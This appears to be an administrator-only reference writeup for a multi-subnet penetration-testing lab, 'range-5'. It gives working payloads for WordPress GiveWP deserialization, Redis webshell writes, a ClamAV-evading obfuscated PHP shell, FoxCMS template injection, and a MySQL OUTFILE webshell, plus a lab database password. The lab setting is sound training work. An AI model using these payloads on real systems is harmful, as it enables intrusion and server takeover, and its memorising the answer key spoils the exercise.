# range-5 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`range-5` · 来源文件：`writeup.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: writeup.md -->

# Range-5 Attack Chain Writeup

## 0. Scope

This writeup describes the intended Range-5 attack path in English, based on `solution/solution.md`, `solution/1.py`, and the current Docker Compose topology. It is written as an attacker-side guide for the lab. It includes the important commands, payload shapes, and reasoning, but it does not duplicate every full exploit implementation.

The attacker is outside the Compose environment. Internal services should be reached through compromised hosts or pivots, not through Docker management commands.

## 1. Topology Summary

Range-5 has five Docker networks:

| Network | Purpose |
|---|---|
| `public_network` | Initial attacker-facing segment |
| `sub_network_1` | First internal segment and Ubuntu pivot layer |
| `sub_network_2` | Redis and FoxCMS branch segment |
| `sub_network_3` | ClamAV-protected upload target segment |
| `sub_network_4` | emlog target segment |

Main pivot hosts:

- `1_wordpress`: `public_network` `.18` and `sub_network_1` `.18`
- `2_ubuntu`: `sub_network_1` `.116` and `sub_network_2` `.116`
- `3_redis`: `sub_network_2` `.212` and `sub_network_3` `.212`
- `6_cms`: `sub_network_2` `.50` and `sub_network_4` `.50`

Main attack path:

```text
External Attacker
  -> 1_wordpress
  -> 2_ubuntu
  -> 3_redis
  -> 5_antivirus
  -> 6_cms
  -> 7_emlog
```

The high-level goal is to move from the public WordPress service into the internal networks, obtain execution on the in-chain hosts, and place the expected marker files.

## 2. Target Map

| Service | Position | Vulnerability |
|---|---|---|
| `1_wordpress` | public `.18`, sub1 `.18` | WordPress with GiveWP 3.16.0, CVE-2024-8353 PHP object injection / deserialization RCE |
| `2_ubuntu` | sub1 `.116`, sub2 `.116` | Writable root cron script local privilege escalation |
| `3_redis` | sub2 `.212`, sub3 `.212` | Unauthenticated Redis `CONFIG SET` webshell write |
| `5_antivirus` | sub3 `.114` | PHP upload service with ClamAV signature bypass leading to webshell/RCE |
| `6_cms` | sub2 `.50`, sub4 `.50` | FoxCMS v1.2 CVE-2025-29306 template injection RCE |
| `7_emlog` | sub4 `.7` | Source disclosure plus upload-directory permission flaw and MySQL `OUTFILE` webshell write |

Non-vulnerable or distraction services include `1_wordpress_db`, `4_not_vulnerable`, and the `.170+` decoy containers.

## 3. Initial Compromise: WordPress GiveWP RCE

The public entry point is `1_wordpress`. It runs WordPress with GiveWP 3.16.0 and is vulnerable to CVE-2024-8353, a PHP object injection / deserialization issue reachable through the GiveWP donation flow.

The relevant endpoint is:

```text
http://${PUBLIC_NET_PREFIX}.18/wp-admin/admin-ajax.php
```

In a local stack with host port forwarding enabled, this may also be reachable as:

```text
http://localhost:${WORDPRESS_PORT}/wp-admin/admin-ajax.php
```

The original solution uses form ID `9`. First obtain a donation nonce:

```text
POST /wp-admin/admin-ajax.php
action=give_donation_form_nonce
give_form_id=9
```

Then submit a crafted donation request to `action=give_process_donation`. The important payload shape is:

```text
give_title=<serialized PHP object chain>
```

The object chain uses GiveWP/Faker classes so that deserialization reaches a callable validator set to `shell_exec`. The command can write a PHP webshell into the WordPress web root:

```bash
echo 'PD9waHAgQHN5c3RlbSgkX1JFUVVFU1RbImNtZCJdID8/ICJpZCIpOz8+' \
  | base64 -d > /var/www/html/shell.php
```

After the webshell is written, verify command execution:

```text
http://${PUBLIC_NET_PREFIX}.18/shell.php?cmd=id
```

Create the normal shell marker for this stage:

```text
http://${PUBLIC_NET_PREFIX}.18/shell.php?cmd=touch%20/tmp/range5_user_shell_marker
```

The WordPress container contains SSH material for the next host under:

```text
/var/www/.ssh
```

The SSH config defines a convenient target for the Ubuntu host.

## 4. Pivot to Ubuntu

Use the SSH key recovered from the WordPress host to access `2_ubuntu` on `sub_network_1`:

```bash
ssh ubuntu-host
```

or explicitly:

```bash
ssh -i /var/www/.ssh/id_ed25519 low@${SUB1_NET_PREFIX}.116
```

The `2_ubuntu` container is multi-homed:

- `${SUB1_NET_PREFIX}.116`
- `${SUB2_NET_PREFIX}.116`

The low-privileged `low` user is restricted by iptables from reaching `sub_network_2`, so local privilege escalation is required before this host is useful as the pivot into the Redis and FoxCMS segment.

## 5. Ubuntu Root Cron Privilege Escalation

Inspecting cron jobs on `2_ubuntu` shows:

```cron
*/5 * * * * root /usr/local/bin/restart-sshd.sh
* * * * * root /opt/time.sh
```

The key weakness is that `/opt/time.sh` is owned by the low-privileged user:

```text
-rwxr-xr-x 1 low low ... /opt/time.sh
```

Because root executes this script every minute, the low user can replace its contents with a root command. For marker creation:

```bash
cat > /opt/time.sh <<'EOF'
#!/usr/bin/env bash
touch /root/range5_root_shell_marker
EOF
chmod +x /opt/time.sh
```

After cron runs, root-level code execution is achieved. To keep access stable, the original solution also notes that root can neutralize the SSH restart job if repeated SSH restarts interfere with the session.

From root on `2_ubuntu`, use this host as the pivot into `sub_network_2`.

## 6. Redis Webshell Write

`3_redis` is reachable from the Ubuntu pivot at:

```text
${SUB2_NET_PREFIX}.212
```

The container runs both Redis and Apache/PHP:

- Redis: `6379`
- HTTP: `80`

Redis is bound to `0.0.0.0`, has protected mode disabled, and does not require authentication. Connect to Redis from the pivot:

```bash
redis-cli -h ${SUB2_NET_PREFIX}.212 -p 6379
```

Write a PHP shell through Redis persistence:

```redis
set shell "\n\n<?php @system($_REQUEST['cmd'] ?? 'id'); ?>\n\n"
config set dir /var/www/html
config set dbfilename shell.php
save
```

Then execute commands through HTTP:

```bash
curl "http://${SUB2_NET_PREFIX}.212/shell.php?cmd=id"
```

Create the normal shell marker:

```bash
curl "http://${SUB2_NET_PREFIX}.212/shell.php?cmd=touch%20/tmp/range5_user_shell_marker"
```

After this stage, `3_redis` can be used as the pivot into `sub_network_3`.

## 7. Antivirus Upload Bypass

`5_antivirus` is on `sub_network_3`:

```text
${SUB3_NET_PREFIX}.114
```

The service is a PHP upload site backed by a ClamAV monitor. Uploaded files are placed under:

```text
/var/www/html/upload
```

The monitor watches the upload directory and scans PHP-like extensions with a custom signature database plus normal ClamAV signatures. The intended weakness is not a framework CVE; it is a signature-bypass upload path. A trivial shell such as `eval($_POST[...])` or `system($_GET[...])` is likely to be removed, but an obfuscated shell can survive.

Example payload shape:

```php
<?php
$fn = 'sys' . 'tem';
$fn($_REQUEST['x'] ?? 'id');
?>
```

Upload it through the form field named `image`:

```bash
curl -F 'image=@shell.php;filename=shell.php' \
  "http://${SUB3_NET_PREFIX}.114/"
```

The application returns the randomized uploaded path under `/upload/`. Request that path to execute commands:

```bash
curl "http://${SUB3_NET_PREFIX}.114/upload/<returned-name>.php?x=id"
```

Create the normal shell marker:

```bash
curl "http://${SUB3_NET_PREFIX}.114/upload/<returned-name>.php?x=touch%20/tmp/range5_user_shell_marker"
```

This confirms execution on `5_antivirus`.

## 8. FoxCMS Template Injection RCE

`6_cms` is reachable from `sub_network_2`:

```text
${SUB2_NET_PREFIX}.50
```

It also bridges into `sub_network_4`:

```text
${SUB4_NET_PREFIX}.50
```

The service runs FoxCMS v1.2 and is vulnerable to CVE-2025-29306, a template injection issue that can execute PHP functions from a crafted request parameter.

The original solution uses the `images/index.html` route and places a template expression in the `id` parameter. Payload shape:

```text
/index.php/images/index.html?id=${exec("<command>")}
```

To write a PHP webshell:

```text
http://${SUB2_NET_PREFIX}.50/index.php/images/index.html?id=%24%7Bexec%28%22echo%20PD9waHAgQHN5c3RlbSgkX1JFUVVFU1RbImNtZCJdID8%2FICJpZCIpOz8%2B%20%7C%20base64%20-d%20%3E%20%2Fvar%2Fwww%2Fhtml%2Fshell.php%22%29%7D
```

Then execute commands:

```bash
curl "http://${SUB2_NET_PREFIX}.50/shell.php?cmd=id"
```

Create the normal shell marker:

```bash
curl "http://${SUB2_NET_PREFIX}.50/shell.php?cmd=touch%20/tmp/range5_user_shell_marker"
```

After this stage, `6_cms` is the intended pivot into `sub_network_4`.

## 9. emlog Source Disclosure and MySQL OUTFILE

`7_emlog` is on `sub_network_4`:

```text
${SUB4_NET_PREFIX}.7
```

The emlog application has no intended public CVE in this lab. The intended path is a self-designed chain:

1. Retrieve the exposed source archive.
2. Extract database credentials from the included config.
3. Trigger an upload path that makes the monthly upload directory writable.
4. Use MySQL `OUTFILE` to write a PHP shell into that directory.

First retrieve the source archive:

```bash
curl -o www.zip "http://${SUB4_NET_PREFIX}.7/www.zip"
```

The archive includes `config.php`, which contains the local MySQL configuration:

```php
const DB_HOST = 'localhost:3306';
const DB_USER = 'root';
const DB_PASSWD = 'bDhaN5RrAROZWKBJoI23';
const DB_NAME = 'emlog';
```

Reviewing the source shows an unsafe permission change in the upload helper:

```php
$uploadFullPath = Option::UPLOADFILE_FULL_PATH . gmdate('Ym') . '/';
chmod($uploadFullPath, 0777);
```

Register a normal emlog user, create a new post, and upload any image. This causes the monthly upload directory to be chmodded writable:

```text
/var/www/html/content/uploadfile/<YYYYMM>/
```

With the database credentials, connect to the emlog MySQL service from a position that can reach `sub_network_4`, then write a PHP shell with `OUTFILE`:

```sql
SELECT "<?php @system($_REQUEST['cmd'] ?? 'id'); ?>"
INTO OUTFILE "/var/www/html/content/uploadfile/<YYYYMM>/shell.php";
```

Execute commands through the written shell:

```bash
curl "http://${SUB4_NET_PREFIX}.7/content/uploadfile/<YYYYMM>/shell.php?cmd=id"
```

Create the normal shell marker:

```bash
curl "http://${SUB4_NET_PREFIX}.7/content/uploadfile/<YYYYMM>/shell.php?cmd=touch%20/tmp/range5_user_shell_marker"
```

This completes the intended emlog stage.

## 10. Verification

Range-5 uses marker files instead of flags.

Expected markers:

| Stage | Service | Marker |
|---|---|---|
| WordPress user shell | `1_wordpress` | `/tmp/range5_user_shell_marker` |
| Ubuntu root shell | `2_ubuntu` | `/root/range5_root_shell_marker` |
| Redis user shell | `3_redis` | `/tmp/range5_user_shell_marker` |
| Antivirus user shell | `5_antivirus` | `/tmp/range5_user_shell_marker` |
| CMS user shell | `6_cms` | `/tmp/range5_user_shell_marker` |
| emlog user shell | `7_emlog` | `/tmp/range5_user_shell_marker` |

Check progress from the host:

```bash
scripts/verify.sh --progress
```

Print the marker contract:

```bash
scripts/verify.sh --instructions
```

## 11. Attack Chain Review

The chain is dependency-driven:

- WordPress is the only intended public entry point.
- WordPress provides the SSH material needed to access Ubuntu.
- Ubuntu requires local privilege escalation before it can reliably pivot into `sub_network_2`.
- Redis demonstrates unauthenticated service abuse that writes a webshell through server-side persistence.
- The antivirus upload service demonstrates that static malware signatures are brittle against minor PHP obfuscation.
- FoxCMS provides command execution and the pivot into the final subnet.
- emlog demonstrates how source disclosure, writable upload directories, and database file-write primitives combine into code execution.

The core lesson is that internal network position, exposed credentials, weak service configuration, and small application-specific flaws can combine into a full post-exploitation path across multiple subnets.
